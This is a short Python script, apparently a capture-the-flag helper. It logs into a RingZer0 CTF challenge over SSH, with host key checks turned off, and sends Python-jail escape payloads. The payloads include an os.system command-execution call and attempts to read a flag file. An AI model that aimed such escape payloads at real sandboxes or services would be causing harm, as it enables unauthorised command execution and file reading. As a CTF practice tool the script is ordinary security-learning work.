#!/usr/bin/env python3
import argparse
import sys
import time

import pexpect


def interact(user, password, port, payloads):
    cmd = (
        f"ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"-o PubkeyAuthentication=no -o PreferredAuthentications=password "
        f"-p {port} {user}@challenges.ringzer0ctf.com"
    )
    child = pexpect.spawn(cmd, encoding="utf-8", timeout=12)
    child.logfile = sys.stdout
    i = child.expect([r"[Pp]assword:", r"continue connecting", pexpect.EOF, pexpect.TIMEOUT])
    if i == 1:
        child.sendline("yes")
        child.expect(r"[Pp]assword:")
    elif i != 0:
        raise SystemExit(f"login prompt failed: index={i}")
    child.sendline(password)
    time.sleep(1)
    for payload in payloads:
        print(f"\n=== PAYLOAD {payload!r} ===", flush=True)
        child.sendline(payload)
        time.sleep(0.7)
    child.sendline("exit")
    try:
        child.expect(pexpect.EOF, timeout=3)
    except pexpect.TIMEOUT:
        child.close(force=True)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--user", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--port", required=True, type=int)
    ap.add_argument("payload", nargs="*")
    args = ap.parse_args()
    payloads = args.payload or [
        "1+1",
        "help",
        "dir()",
        "__import__('os').system('id')",
        "open('/home/pyjail2/flag').read()",
        "open('flag').read()",
    ]
    interact(args.user, args.password, args.port, payloads)


if __name__ == "__main__":
    main()
